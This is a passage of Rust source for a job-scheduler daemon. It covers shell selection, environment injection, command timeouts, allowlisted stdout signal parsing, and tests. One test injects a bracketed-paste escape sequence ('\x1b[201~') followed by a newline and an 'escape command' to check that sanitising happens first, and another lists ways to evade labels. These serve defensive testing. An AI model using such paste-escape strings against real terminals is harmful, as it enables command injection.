///   탐지는 프로세스 1회만(OnceLock) — 매 발화 파일시스템 조회를 피한다.
/// unix: 종전 그대로 ("sh","-c") — 무변경.
fn command_shell() -> (String, &'static str) {
    #[cfg(windows)]
    {
        static BASH: std::sync::OnceLock<Option<String>> = std::sync::OnceLock::new();
        let found = BASH.get_or_init(|| {
            std::env::current_exe()
                .ok()
                .and_then(|p| p.parent().map(|d| d.to_path_buf()))
                .and_then(|d| resolve_bash_in(windows_bash_candidates(&d)))
                .map(|p| p.to_string_lossy().into_owned())
        });
        match found {
            Some(bash) => (bash.clone(), "-c"),
            None => ("cmd".to_string(), "/C"),
        }
    }
    #[cfg(not(windows))]
    {
        ("sh".to_string(), "-c")
    }
}

/// 폴백 경고 재발행 판정(순수 — 회귀 핀·OS 무관 컴파일). cmd 폴백(flag=="/C")일 때
/// 미발행(last=0)이거나 마지막 발행에서 1시간 이상 지났으면 true.
/// ★R2 codex medium 수용: 종전 프로세스당 1회(AtomicBool)는 첫 발행이 구독자 부재 시점에
/// 떨어지면 프로세스 생존 내내 재발행이 없어 사실상 무음으로 회귀했다 — 유계 재발행으로 교체.
#[cfg(any(windows, test))]
fn should_warn_fallback(flag: &str, last_emit_epoch: u64, now_epoch: u64) -> bool {
    const THROTTLE_SECS: u64 = 3600;
    if flag != "/C" {
        return false;
    }
    last_emit_epoch == 0 || now_epoch.saturating_sub(last_emit_epoch) >= THROTTLE_SECS
}

/// ★폴백 가시화(0.14.1 강화 — 상류에 없음): Windows에서 동봉 bash 미탐지로 cmd /C 폴백이 선택되면
/// schedule.warning 을 발행한다(시간당 최대 1회 — should_warn_fallback). 폴백은 POSIX 페이로드 잡의
/// 확정 실패 경로인데, 종전엔 그 사실 자체가 어디에도 표면화되지 않았다(무음 금지 원칙). 실패 개별
/// 건은 A1(schedule.error)이 잡고, 이 경고는 "왜 전부 실패하는가"의 근본 원인을 알린다.
/// command·text_command **양 경로 공통**으로 호출한다(fire_command·fire_push).
#[cfg(windows)]
fn warn_shell_fallback(daemon: &Arc<Daemon>, flag: &str) {
    use std::sync::atomic::{AtomicU64, Ordering};
    static LAST_EMIT: AtomicU64 = AtomicU64::new(0);
    let now = now_epoch() as u64;
    let last = LAST_EMIT.load(Ordering::Relaxed);
    if should_warn_fallback(flag, last, now)
        && LAST_EMIT
            .compare_exchange(last, now, Ordering::Relaxed, Ordering::Relaxed)
            .is_ok()
    {
        daemon.bus.publish(
            "schedule.warning",
            "schedule",
            None,
            json!({"kind": "shell-fallback",
                   "detail": "동봉 bash.exe 미탐지 — cmd /C 폴백. POSIX 페이로드 잡은 실패한다(schedule.error 로 개별 표면화)"}),
        );
    }
}

/// 스케줄 발화 자식에 얹을 env 주입 쌍 — ★T-0147-7 W1a(A17)에서 **`cys::spawn_env_pairs` 로 승격**했다.
/// 같은 규약(PATH 선두주입 + HOME←USERPROFILE backfill)이 pane 스폰(state.rs)에도 필요한데 사본이
/// 없어 Windows pane 이 `$HOME` 붕괴로 훅 발화를 잃었다 — 사본 증식 대신 lib 단일 소유로 옮겼다.
/// 회귀 핀(아래 `spawn_env_injects_runtime_path_and_backfills_home`)은 이제 `cys::spawn_env_pairs`
/// 를 직접 호출해 **lib 구현 자체**를 결박한다 — 사본이 아니라 SOT 를 검증한다(RC1).
///
/// ★SEAL-1 판정(2026-08-01): `schedule.json`·빌트인 잡의 `python3 …javis_*.py` 페이로드에는
/// `PYTHONDONTWRITEBYTECODE=1` 접두를 **넣지 않는다** — 잡은 전부 이 함수를 거쳐 스폰되고
/// `spawn_env_pairs` 가 그 쌍을 이미 싣기 때문이다(페이로드마다 접두를 박으면 잡이 추가될 때
/// 또 빠지는 규약 산재가 된다). 즉 잡 명령은 무변경이고 봉인은 env 상속으로 달성된다.
///
/// spawn_env_pairs 를 현재 프로세스 env 로 계산해 명령에 적용한다(run_text_command·fire_command 공용).
fn apply_spawn_env(cmd: &mut tokio::process::Command) {
    let exe_dir = std::env::current_exe()
        .ok()
        .and_then(|p| p.parent().map(|d| d.to_path_buf()))
        .unwrap_or_else(|| PathBuf::from("."));
    for (k, v) in cys::spawn_env_pairs_from_process(&exe_dir) {
        cmd.env(k, v);
    }
}

/// ★T-0147-2 §1-B N6b / 층1 I2 — 게이트 신호 allowlist(deny-by-default).
///
/// 여기 없는 name 은 버린다. stdout 은 **신뢰 경계 밖**(잡이 임의 문자열을 찍는다)이라
/// 열어두면 미지 토큰이 `gate.*` 이벤트 이름 공간과 CC 배지판을 오염시킨다.
/// ★확장 시 python 게이트(`javis_report_gate.py`)와 **동시 갱신**할 것 — 한쪽만 늘리면
/// 게이트는 신호를 보내는데 데몬이 조용히 버리는 무음 고장이 된다.
const GATE_SIGNAL_ALLOWLIST: &[&str] = &["state_unwritable"];

/// 게이트 stdout 요약에서 기계 토큰 `gate_signal=<name>` 을 뽑는다(순수 — 부작용0·테스트 핀).
///
/// 왜 stdout 인가: 게이트가 state_dir 에 쓸 수 없으면 원장에도 badges.json 에도 아무 흔적을
/// 남길 수 없다 — 같은 state 를 oracle 로 기대하는 것이 자기모순(설계 R3-GATE)이다. stdout
/// 요약 1줄은 이미 `schedule.command_done` 텔레메트리에 실려 나가는 **확립된 채널**이라,
/// 새 채널을 만들지 않고 state 외부 oracle 을 얻는다.
///
/// 문법: `[a-z_]{1,40}`, 중복 제거, 상한 4(한 잡이 이벤트를 폭주시키지 못하게).
pub fn gate_signals_from_stdout(stdout: &str) -> Vec<String> {
    const TOKEN: &str = "gate_signal=";
    const MAX_SIGNALS: usize = 4;
    const MAX_NAME: usize = 40;
    let mut out: Vec<String> = Vec::new();
    for line in stdout.lines() {
        let mut rest = line;
        while let Some(pos) = rest.find(TOKEN) {
            let tail = &rest[pos + TOKEN.len()..];
            rest = tail; // 같은 줄의 다음 토큰까지 훑는다
            let name: String = tail
                .chars()
                .take_while(|c| c.is_ascii_lowercase() || *c == '_')
                .take(MAX_NAME + 1) // +1 로 받아 길이 초과를 '절단'이 아니라 '거부'로 판정
                .collect();
            if name.is_empty() || name.len() > MAX_NAME {
                continue;
            }
            if !GATE_SIGNAL_ALLOWLIST.contains(&name.as_str()) {
                continue;
            }
            if out.iter().any(|n| n == &name) {
                continue;
            }
            out.push(name);
            if out.len() >= MAX_SIGNALS {
                return out;
            }
        }
    }
    out
}

/// S.06: the runs of command jobs that go now: number, job, begin, how often said. In memory only: a daemon that starts anew holds nobody back.
static COMMAND_RUNS: std::sync::Mutex<Vec<(u64, String, std::time::Instant, u64)>> = std::sync::Mutex::new(Vec::new());

/// One run of a command job; dropped when its process has ended.
struct CommandRun(u64);

impl CommandRun {
    /// Err: the job's last run still goes, for so long already, and this turn is skipped. A one-shot (`at`) is never skipped: it has
    /// left the file, its turn does not come again. The bool: this turn says it as an error ([`hold_is_told`]).
    fn begin(job: &Job) -> Result<Self, (Duration, bool)> {
        let mut runs = COMMAND_RUNS.lock().unwrap_or_else(|e| e.into_inner());
        if let Some((age, said)) = runs.iter_mut().rev().find(|r| r.1 == job.id).map(|r| (r.2.elapsed(), &mut r.3)) {
            if job.at.is_none() && last_run_blocks(&job.id, age) {
                return Err((age, hold_is_told(age, said)));
            }
        }
        let no = runs.last().map_or(0, |r| r.0 + 1);
        runs.push((no, job.id.clone(), std::time::Instant::now(), 0));
        Ok(Self(no))
    }
}

impl Drop for CommandRun {
    fn drop(&mut self) {
        COMMAND_RUNS.lock().unwrap_or_else(|e| e.into_inner()).retain(|r| r.0 != self.0);
    }
}

/// A run that still goes holds the next turn back. A built-in job must come (the only repair of a dead department is one), so a run of
/// it that hangs does so only until the daemon gives up on it at 600 s, less one tick: a job of every 10 minutes misses no turn.
fn last_run_blocks(id: &str, age: Duration) -> bool {
    age < Duration::from_secs(600 - TICK_SECS) || !builtin_jobs().iter().any(|j| j["id"] == id)
}

/// 0156-FLOORDIP: a job held back by a run of ten minutes and more is said: once, then at every full day of that run.
fn hold_is_told(age: Duration, said: &mut u64) -> bool {
    let due = if age.as_secs() < 600 { 0 } else { 1 + age.as_secs() / 86_400 };
    std::mem::replace(said, due) < due
}

async fn read_all(pipe: Option<impl tokio::io::AsyncRead + Unpin>) -> std::io::Result<Vec<u8>> {
    let mut all = Vec::new();
    if let Some(mut pipe) = pipe {
        tokio::io::AsyncReadExt::read_to_end(&mut pipe, &mut all).await?;
    }
    Ok(all)
}

/// The command line a job's shell is given, plus variables to set for it (A6935 item 4). `flag` is the shell's: "-c" or "/C".
/// `cmd /C` (Windows with no POSIX shell) knows neither `VAR=value cmd` nor `${VAR:-default}`: the assignments become
/// variables of the child and the pack path is written out. A POSIX shell gets the line as written.
fn line_for_shell(flag: &str, command: &str, pack: &str, home: &str) -> (String, Vec<(String, String)>) {
    let mut vars = Vec::new();
    if flag != "/C" {
        return (command.to_string(), vars);
    }
    let mut rest = command;
    while let Some((name, tail)) = rest.split_once('=') {
        if name.is_empty() || !name.bytes().all(|b| b.is_ascii_uppercase() || b == b'_') {
            break;
        }
        let Some((value, after)) = tail.split_once(' ') else { break };
        if value == format!("\"${{{name}:-$HOME}}\"") {
            if std::env::var_os(name).is_none() {
                vars.push((name.to_string(), home.to_string()));
            }
        } else {
            vars.push((name.to_string(), value.to_string()));
        }
        rest = after;
    }
    (rest.replace("${CYS_PACK_DIR:-$HOME/.cys/pack}", pack), vars)
}

async fn fire_command(daemon: &Arc<Daemon>, job: &Job) -> Result<String, String> {
    let command = job
        .command
        .as_deref()
        .ok_or("command job missing 'command'")?;
    let run = match CommandRun::begin(job) {
        Ok(run) => run,
        Err((age, true)) => return Err(format!("the last run of this job, begun {} s ago, is still going: the job does not run again before that one has ended", age.as_secs())),
        Err((age, false)) => return Ok(format!("skipped: the last run of this job, begun {} s ago, is still going", age.as_secs())),
    };
    let (shell, flag) = command_shell();
    #[cfg(windows)]
    warn_shell_fallback(daemon, flag);
    // A6935 item 4: the product's own commands only; a user's command reaches the shell as written.
    let genuine = builtin_jobs().iter().any(|b| b["command"].as_str() == Some(command));
    let (line, vars) = match genuine {
        true => line_for_shell(flag, command, &cys::pack::pack_dir().to_string_lossy(), &cys::home_dir().to_string_lossy()),
        false => (command.to_string(), Vec::new()),
    };
    let mut c = tokio::process::Command::new(shell);
    c.arg(flag).arg(&line).envs(vars).hide_console();
    apply_spawn_env(&mut c); // run_text_command 와 동일 — 동봉 runtime PATH·HOME 주입
    let mut child = c.stdout(std::process::Stdio::piped()).stderr(std::process::Stdio::piped()).spawn().map_err(|e| e.to_string())?;
    let (stdout, stderr) = (read_all(child.stdout.take()), read_all(child.stderr.take()));
    // The run lasts as long as its process: behind the deadline too, when nobody waits for it any more, and no longer when
    // something it left behind keeps its output open.
    let ended = tokio::spawn(async move {
        let status = child.wait().await;
        drop(run);
        status
    });
    let output = async {
        let (status, stdout, stderr) = tokio::join!(ended, stdout, stderr);
        Ok::<_, std::io::Error>(std::process::Output { status: status??, stdout: stdout?, stderr: stderr? })
    };
    let out = tokio::time::timeout(Duration::from_secs(600), output)
        .await
        .map_err(|_| "command timed out (600s)".to_string())?
        .map_err(|e| e.to_string())?;
    daemon.bus.publish(
        "schedule.command_done",
        "schedule",
        None,
        json!({"job_id": job.id, "exit": out.status.code(),
               "stdout_tail": String::from_utf8_lossy(&out.stdout).chars().rev().take(400).collect::<String>().chars().rev().collect::<String>()}),
    );
    // ★T-0147-2 §1-B N6b: stdout 기계 토큰 → 데몬 사실로 승격(state 외부 oracle).
    // 아래 exit≠0 Err 반환 **앞**에 두는 이유: 게이트는 항상 exit 0 이지만 계약은 종료코드와
    // 무관하다 — 실패 경로에서 신호가 증발하면 "쓰기 불능"을 알릴 유일한 채널이 닫힌다.
    for name in gate_signals_from_stdout(&String::from_utf8_lossy(&out.stdout)) {
        daemon.bus.publish(
            &format!("gate.{name}"),
            "alert",
            None,
            json!({"job_id": job.id, "signal": name}),
        );
        // CC 배지 축(alerts.rs) — 이벤트는 흘러가지만 배지는 TTL 동안 남아 사람이 본다.
        crate::alerts::note_gate_signal(&format!("gate.{name}"), json!({"job_id": job.id}));
    }
    // 실패 표면화: 종전엔 exit≠0 도 Ok 로 삼켜 schedule.fired 가 나갔다 — 잡이 매 주기 실패해도
    // 이벤트만 보면 '발화 성공'으로 읽혔다(무음 고장). run_text_command 와 같은 형태로 Err 를
    // 돌려 fire()가 schedule.error(job_id·exit·stderr 꼬리)를 발행하게 한다.
    // command_done 은 그대로 유지(exit·stdout 관측자 무회귀). 성공(exit 0) 경로는 무변경.
    if !out.status.success() {
        return Err(format!(
            "command 비정상 종료({:?}): {}",
            out.status.code(),
            String::from_utf8_lossy(&out.stderr)
                .chars()
                .rev()
                .take(200)
                .collect::<String>()
                .chars()
                .rev()
                .collect::<String>()
        ));
    }
    Ok(format!("command exit={:?}", out.status.code()))
}

/// CLI `schedule list`용: jobs + last_fired 스냅샷 + (U4-B2①) 잡별 결과 원장.
/// `last_fired` 는 "발화 시각"(발화 **전** 기록)이고, 결과는 `job_results` 가 말한다 —
/// 둘을 함께 봐야 "제때 돌았는데 매번 실패"를 구분한다. 원장은 데몬 메모리라 재시작 이후분만 있다.
pub fn status(daemon: &Daemon) -> serde_json::Value {
    let jobs = load_jobs();
    let state = load_state(daemon);
    let job_results = job_result_ledger()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .to_json();
    json!({
        "schedule_path": schedule_path().to_string_lossy(),
        "jobs": jobs,
        "last_fired": state.last_fired,
        "job_results": job_results,
        "job_results_scope": "daemon-memory (since daemon start)",
        // 수리 세대 노출(가산 필드) — 릴리스 게이트 마커의 live 참조 지점(링커 제거 불가 보장)
        "fix_generation": FIX_GENERATION,
        "text_command_notes": text_command_notes_at(&schedule_path()),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::NaiveDate;
    use std::sync::atomic::{AtomicU64, Ordering};

    /// ★R1 심층 방어 층3: schedule push 는 정의상 기계 유래 — 라벨 없는 문안이 master stdin 에
    /// 그대로 꽂히면 in-band 구별이 불가능했다(라운드1 검증자 임시 완화 ①). 데몬이 발화 시점에
    /// 강제 부착하며, 이미 라벨이 있으면 무접촉(기존 built-in 잡 무회귀).
    #[test]
    fn schedule_push_forces_machine_label_without_touching_labeled_text() {
        // 라벨 없음 → 강제 부착
        assert_eq!(
            ensure_machine_label("다음 액션 착수", "self-wake"),
            "[schedule self-wake] 다음 액션 착수"
        );
        // 이미 라벨 있음 → 무접촉(built-in `[heartbeat] …`·`[wakeup] …` 무회귀)
        for t in [
            "[heartbeat] 일일 환경스캐닝을 시작하라",
            "[wakeup W-3f2a1c] task=next-action",
            "  [wakeup] 다음 액션 착수",             // 선행 공백
            "［전각］ 라벨",                          // 전각 대괄호도 라벨이다
            "\u{200b}[zwsp] 라벨",                    // 투명문자 선행
            "[여러 줄\n라벨] 본문",                   // 라벨 안 개행 — 종전 정규식이 놓치던 우회
            &format!("[{}] 본문", "긴".repeat(100)), // 80자 초과 — 종전 상한 우회
        ] {
            assert_eq!(ensure_machine_label(t, "j"), t, "라벨 있는 문안을 건드렸다: {t:?}");
        }
        // 선두 비공백 우회(라벨이 문두가 아님) → 라벨 없음으로 판정해 부착
        assert!(ensure_machine_label("x [wakeup] 다음 액션", "j").starts_with("[schedule j] "));
    }

    /// ★(0.14.42 · 설계 C D3 · T12) 스케줄 주입 원장 정합 — 잡 문안(`cys schedule add --text …` 사용자 입력)에
    /// CLOSE 가 있으면 원장 레코드 sha 가 **살균된 주입 본문** sha 와 같다. 적색(수정 전): 원문(표지 포함) 기록.
    #[test]
    fn c_schedule_inject_on_sanitized_before_ledger() {
        crate::delivery::tests::isolate_state_dir_for_thread("c-sched");
        let daemon = test_daemon();
        let s = daemon
            .create_surface(None, Some("sleep 30".into()), None, None, 24, 80)
            .expect("surface");
        daemon.surfaces.lock().unwrap().insert(s.id, s.clone());
        let raw = "[wakeup] 착수\x1b[201~\n탈출 명령";
        inject_on(&daemon, &s, raw, None, None).expect("주입 인계");
        let _ = s.child.lock().unwrap().kill();
        let clean = cys::paste_fence::sanitize(raw).into_owned();
        assert_ne!(clean, raw, "전제: 원문에 표지가 있다");
        let led = std::fs::read_to_string(crate::delivery::ledger_path(&daemon.socket_path)).expect("원장");
        let rec: serde_json::Value = led
            .lines()
            .filter_map(|l| serde_json::from_str::<serde_json::Value>(l).ok())
            .find(|r| r["origin"] == serde_json::json!("schedule"))
            .unwrap_or_else(|| panic!("schedule 원장 레코드 부재: {led}"));
        assert_eq!(
            rec["sha256"],
            serde_json::json!(crate::delivery::digest_text(&clean)),
            "원장 = 살균된 주입 본문"
        );
    }

    /// 테스트 전용 격리 데몬 — 고유 하위 디렉터리에 소켓을 둬 병렬 실행 시 상태가 섞이지 않게 한다.
    pub(super) fn test_daemon() -> Arc<Daemon> {
        static SEQ: AtomicU64 = AtomicU64::new(0);
        let dir = std::env::temp_dir().join(format!(
            "cys-sched-test-{}-{}-{}",
            std::process::id(),
            now_epoch().to_bits(),
            SEQ.fetch_add(1, Ordering::Relaxed)
        ));
        let _ = std::fs::create_dir_all(&dir);
        Daemon::new(dir.join("cysd.sock"))
    }

    fn builtin_job(id: &str) -> Job {
        let bj = builtin_jobs().into_iter().find(|j| j["id"] == json!(id)).expect("built-in job");
        serde_json::from_value(bj).expect("a built-in job parses as Job")
    }

    /// ★S1-QUIET: each built-in job's outcome comes from its own report, and anything the report does not show is not clean.
    #[test]
    fn s1quiet_builtin_outcome_reads_each_jobs_own_report() {
        use cys::seat_lines::Outcome;
        let snap = "[heartbeat] phoenix 세대 스냅샷 정기화(6h·P2-4) — 손상 치유 소스 최신화.\n[snapshot] 세대 생성: 20000101T000000Z  (파일 100건, 누락 0건, 선택부재 2건)\n[gc] 1세대 삭제, 10세대 보관";
        assert_eq!(builtin_outcome("phoenix-snapshot-6h", snap), Outcome { rc: Some(0), missing: Some(0) });
        assert_eq!(builtin_outcome("phoenix-snapshot-6h", &snap.replace("누락 0건", "누락 3건")).missing, Some(3));
        assert_eq!(builtin_outcome("phoenix-snapshot-6h", "[heartbeat] phoenix ...\nTraceback (most recent call last):").missing, None, "no count = not clean");
        let drill_ok = "[heartbeat] phoenix 주간 격리 드릴 ...\n  [PASS] T7 경합 승격\n  [PASS] T8 B-320 충돌 접미 보존\n=== self-test 전체 PASS ===";
        assert_eq!(builtin_outcome("phoenix-drill-weekly", drill_ok).rc, Some(0));
        assert_ne!(builtin_outcome("phoenix-drill-weekly", &format!("{drill_ok}\n  [FAIL] T9 x")).rc, Some(0), "a FAIL row");
        assert_ne!(builtin_outcome("phoenix-drill-weekly", "[heartbeat] drill\nTraceback (x)").rc, Some(0), "no PASS row");
        let audit = |hard: &str| format!("[heartbeat] RSI 학습 TTL 감사 ...\n{{\"expired_tombstoned\": [], \"refs_hard_fail\": {hard}, \"lapsed\": [], \"hard_fail\": {}}}", hard != "[]");
        assert_eq!(builtin_outcome("learn-ttl-audit", &audit("[]")).rc, Some(0));
        assert_ne!(builtin_outcome("learn-ttl-audit", &audit("[\"x\"]")).rc, Some(0), "a hard-fail entry");
        assert_ne!(builtin_outcome("learn-ttl-audit", "[heartbeat] audit\nnot json").rc, Some(0), "unreadable");
    }

    /// ★S1-QUIET FIX 1 Q1 (codex r1 M1, gemini r1 M1(c); TICKET-S1-QUIET-FIX1): a built-in's line is quieted only on the
    /// producer's OWN whole-run success - never on "no failure word in the visible tail". The drill case is codex's saved run
    /// (~/.cys/state/reviewer-codex/s1-quiet-check/drill-failed.out): do_self_test failed T5 (rc 1, its FAIL line on stderr),
    /// and `2>&1 | tail -5` kept only earlier [PASS] rows. The success line `=== self-test 전체 PASS ===` is printed only after
    /// every check (javis_state_snapshot.py do_self_test, just before `return 0`). The audit's own `hard_fail` (refs, chain or
    /// enqueue) decides, not one of its three causes. A built-in with no outcome reader is not clean.
    #[test]
    fn s1quiet_fix1_a_builtin_is_quiet_only_on_the_producers_own_success() {
        let drill_failed = r#"[heartbeat] phoenix 주간 격리 드릴(원자성·중단내성 self-test·라이브 무접촉) — 실전이 첫 테스트인 상태 종료(축E E2).
  [PASS] T2 승격 직전 중단 → 최종 세대 미증가(반파 없음), .tmp 잔재 1건
[snapshot] 세대 생성: 20000102T000000Z-1  (파일 1건, 누락 0건, 선택부재 0건)
  [PASS] T3 다음 실행이 반파 .tmp 잔재 청소 + 정상 세대 추가
  [PASS] T3' 살아 있는 pid 의 오래된 .tmp 잔재 보호
  [PASS] T4 원본 상태 파일 불파괴(읽기 전용 소비자)"#;
        let drill_normal = r#"[heartbeat] phoenix 주간 격리 드릴(원자성·중단내성 self-test·라이브 무접촉) — 실전이 첫 테스트인 상태 종료(축E E2).
  [PASS] T7 경합 승격: 자리 2개를 뺏겨도 세대 유실 없음(20000102T000000Z-2 · 디스크 실재 · verify OK) · 경합자 2건 불파괴
  [PASS] T8 B-320 충돌 접미 보존(-1 이 더 나중 · 초·날짜 귀속 불변)
  [PASS] T9 B-321 레인별 풀: 본부 6/6 보관 · 부재 레인은 최신 1건만
  [PASS] T10 결정 7 레인별 정본 카드 선택(본부 ~/_round · 부서 <pack>/round · 대체 없음)
=== self-test 전체 PASS ==="#;
        assert_ne!(builtin_outcome("phoenix-drill-weekly", drill_failed).rc, Some(0), "codex M1: a failed self-test (T5) with only PASS rows in the tail");
        assert_eq!(builtin_outcome("phoenix-drill-weekly", drill_normal).rc, Some(0), "control: the whole-run PASS line");
        let audit = |tail: &str| format!("[heartbeat] RSI 학습 TTL 감사 ...\n{{\"expired_tombstoned\": [], \"refs_hard_fail\": []{tail}}}");
        assert_ne!(builtin_outcome("learn-ttl-audit", &audit(", \"chain_hard_fail\": [{\"round\": \"r1\"}], \"hard_fail\": true")).rc, Some(0), "gemini M1(c): chain hard-fail");
        assert_ne!(builtin_outcome("learn-ttl-audit", &audit(", \"chain_hard_fail\": [], \"enqueue_failed\": true, \"hard_fail\": true")).rc, Some(0), "gemini M1(c): enqueue failed");
        assert_ne!(builtin_outcome("learn-ttl-audit", &audit(", \"chain_hard_fail\": []")).rc, Some(0), "no hard_fail field = not proved clean");
        assert_eq!(builtin_outcome("learn-ttl-audit", &audit(", \"chain_hard_fail\": [], \"hard_fail\": false")).rc, Some(0), "control: hard_fail false");
        assert_ne!(builtin_outcome("fleet-digest", "[heartbeat] fleet digest ...").rc, Some(0), "a built-in with no outcome reader is not clean");
        let snap = "[snapshot] 세대 생성: 20000101T000000Z  (파일 3건, 누락 0건, 선택부재 0건)";
        assert_ne!(builtin_outcome("phoenix-snapshot-6h", &format!("{snap}\nTraceback (most recent call last):\n  File x")).missing, Some(0), "a traceback after the count");
    }

    /// ★S1-QUIET: only a GENUINE built-in job (id and text_command both the code's own) carries a class key.
    #[test]
    fn s1quiet_seat_line_key_only_for_genuine_builtin_jobs() {
        let j = builtin_job("phoenix-snapshot-6h");
        assert_eq!(seat_line_key(&j).as_deref(), Some("schedule.phoenix-snapshot-6h"));
        let mut user = j.clone();
        user.text_command = Some("printf '[heartbeat] mine\\n'".into());
        assert_eq!(seat_line_key(&user), None, "a user job reusing a reserved id is not routed");
    }

    /// ★S1-QUIET BAR 1 (the seat-605 cell, wired): a clean phoenix snapshot line for the master seat is written to the lane's
    /// seat-line ledger and not delivered; with missing > 0 it is delivered (F3); a non-master seat is never routed.
    #[test]
    fn s1quiet_a_clean_builtin_heartbeat_for_master_is_ledgered() {
        let daemon = test_daemon();
        daemon.roles.lock().unwrap().insert("master".into(), 7);
        let j = builtin_job("phoenix-snapshot-6h");
        let clean = "[heartbeat] phoenix 세대 스냅샷 정기화(6h·P2-4) — x\n[snapshot] 세대 생성: 2026  (파일 100건, 누락 0건, 선택부재 2건)";
        let r = seat_line_route(&daemon, &j, 7, clean);
        assert!(r.as_deref().is_some_and(|s| s.starts_with("ledgered")), "{r:?}");
        let state = crate::state::state_dir(&daemon.socket_path);
        let rows = cys::seat_lines::read(&state, &Default::default()).unwrap().rows;
        assert_eq!((rows.len(), rows[0].key.as_str(), rows[0].text.as_str()), (1, "schedule.phoenix-snapshot-6h", clean));
        assert_eq!(seat_line_route(&daemon, &j, 7, &clean.replace("누락 0건", "누락 2건")), None, "missing > 0 = delivered (F3)");
        assert_eq!(seat_line_route(&daemon, &j, 8, clean), None, "not the master seat");
        assert_eq!(classify_fire_result(&Ok(r.unwrap())), JobResultKind::Ok, "a ledgered run is a good run");
    }

    /// ★S1-WIRING-MGRLOOP (RULING-S1-WIRING-MGRLOOP-01 (1) · step90-plan I-5 / I-6): the nightly research loop's two built-in rows
    /// with the ruled values - the gate every 10 minutes (base only); the run a fresh claude seat of role mgrloop-run, reaped after
    /// 1800 s, with a static one-line start text, never due by itself (no time, no interval, no at: only `run-now` from the gate).
    /// Both sit after overseer-twin (the T6 source hash covers the rows above) and the repair job stays last.
    #[test]
    fn mgrloop_rows_carry_the_ruled_values() {
        let jobs = builtin_jobs();
        let find = |id: &str| jobs.iter().find(|j| j["id"].as_str() == Some(id)).cloned();
        let gate = find("mgrloop-gate").expect("the built-in row mgrloop-gate");
        assert_eq!(gate, json!({
            "id": "mgrloop-gate",
            "every_minutes": 10,
            "action": "command",
            "base_only": true,
            "command": "python3 -I -B \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_mgrloop.py\" gate",
            "_builtin": "mgrloop",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }));
        let run = find("mgrloop-run").expect("the built-in row mgrloop-run");
        assert_eq!(run, json!({
            "id": "mgrloop-run",
            "action": "push",
            "to": "mgrloop-run",
            "fresh": true,
            "close_after_secs": 1800,
            "base_only": true,
            "launch": {"role": "mgrloop-run", "agent": "claude"},
            "text": "Tonight's research run: begin at PHASE 1 of the checklist above.",
            "_builtin": "mgrloop",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }));
        let job: Job = serde_json::from_value(run).expect("mgrloop-run deserializes as a Job");
        let today = chrono::Local::now().date_naive();
        assert_eq!(schedule_for(&job, today), None, "never due at a time of day");
        assert!(!job_interval_due(&job, 0, now_epoch() as i64), "never due by an interval");
        assert!(job.at.is_none() && job.fresh && !job.uses_queue(), "one-shot-free, fresh, direct push");
        assert_eq!(effective_close_ttl(&job), Some(1800), "reaped after 1800 s");
        let ids: Vec<&str> = jobs.iter().filter_map(|j| j["id"].as_str()).collect();
        let at = |id: &str| ids.iter().position(|x| *x == id).unwrap();
        assert_eq!((at("mgrloop-gate"), at("mgrloop-run")), (at("overseer-twin") + 1, at("overseer-twin") + 2),
                   "the rows follow overseer-twin");
        assert_eq!(ids.last().copied(), Some(REPAIR_JOB_ID), "the repair job stays last");
    }

    // ★B2-1(W3): built-in 잡 부트 ensure idempotency — 부재 생성·재실행 무접촉(중복 0)·구버전 갱신·사용자 잡 보존.
    #[test]
    fn builtin_jobs_ensure_idempotent_and_versioned() {
        // 사용자 잡 1개로 시작(cys schedule add 시뮬).
        let mut jobs: Vec<serde_json::Value> = vec![json!({
            "id": "user-custom-job", "every_minutes": 30, "action": "push", "to": "master"
        })];

        // 1차: built-in 9개(phoenix2 + learn2 + cycle2 + formation1 + promote1 + alert1) 생성 → changed=true.
        // ★(0.14.31 · WP-3 B) 계수 갱신: 신규 id `cso-alert-inbox-check-60m` 1건 append.
        //   버전은 **범프하지 않았다**(신규 id 는 버전 무관 append — 아래 범프 금지 핀 유지).
        let (c1, conf1, _) = apply_builtin_jobs(&mut jobs);
        assert!(c1, "1차 ensure 는 built-in 잡을 생성해야 한다");
        assert!(conf1.is_empty(), "conflict 없음(예약 id 미선점)");
        let ids: Vec<&str> = jobs.iter().filter_map(|j| j["id"].as_str()).collect();
        assert!(ids.contains(&"phoenix-snapshot-6h") && ids.contains(&"phoenix-drill-weekly"));
        assert!(
            ids.contains(&"learn-ttl-audit") && ids.contains(&"fleet-digest"),
            "learn gaps C12③ 잡 2종 생성"
        );
        assert!(
            ids.contains(&"cycle-autopilot-tick") && ids.contains(&"cycle-verifier-watchdog"),
            "R6 W0-4/W0-5 cycle 잡 2종 생성"
        );
        assert!(
            ids.contains(&"formation-heartbeat"),
            "T9 P3-1 ⓑ 상비편성 심박 잡 생성"
        );
        assert!(
            ids.contains(&"ceo-promote-pending-tick"),
            "T10 P3-2 대기형 승격 집행 틱 잡 생성"
        );
        assert!(ids.contains(&"user-custom-job"), "사용자 잡은 보존돼야 한다");
        // ★0.15.0 (T6 · C7 7.13): the appended `repair-probation-tick` — the old expectation was
        //   `assert_eq!(jobs.len(), 10, "사용자1 + built-in9")`; the version pin below stays 2.
        // ★S1-SUPERVISOR 19b: + `overseer-twin` (was `assert_eq!(jobs.len(), 11, "사용자1 + built-in10")`).
        // ★S1-WIRING-MGRLOOP: + `mgrloop-gate`, `mgrloop-run` (was `assert_eq!(jobs.len(), 12, "사용자1 + built-in11")`).
        // ★S1-CONTEXT (row I-7, step 90b): + `context-fold-gate` (was `assert_eq!(jobs.len(), 14, "사용자1 + built-in13")`).
        assert_eq!(jobs.len(), 15, "사용자1 + built-in14");
        assert!(ids.contains(&REPAIR_JOB_ID), "T6 appended job created");
        // 주기 정합(typed): snapshot=6h(360), drill=7일(10080), audit=일(1440), digest=7일(10080),
        // cycle tick=매분(1), verifier watchdog=10분(10), formation heartbeat=10분(10),
        // ceo promote tick=10분(10).
        let period = |id: &str| {
            jobs.iter()
                .find(|j| j["id"].as_str() == Some(id))
                .and_then(|j| j["every_minutes"].as_u64())
        };
        assert_eq!(period("phoenix-snapshot-6h"), Some(360), "snapshot 6h");
        assert_eq!(period("phoenix-drill-weekly"), Some(10080), "drill 7일");
        assert_eq!(period("learn-ttl-audit"), Some(1440), "learn audit 일 1회");
        assert_eq!(period("fleet-digest"), Some(10080), "fleet digest 주 1회");
        assert_eq!(period("cycle-autopilot-tick"), Some(1), "cycle tick 매분");
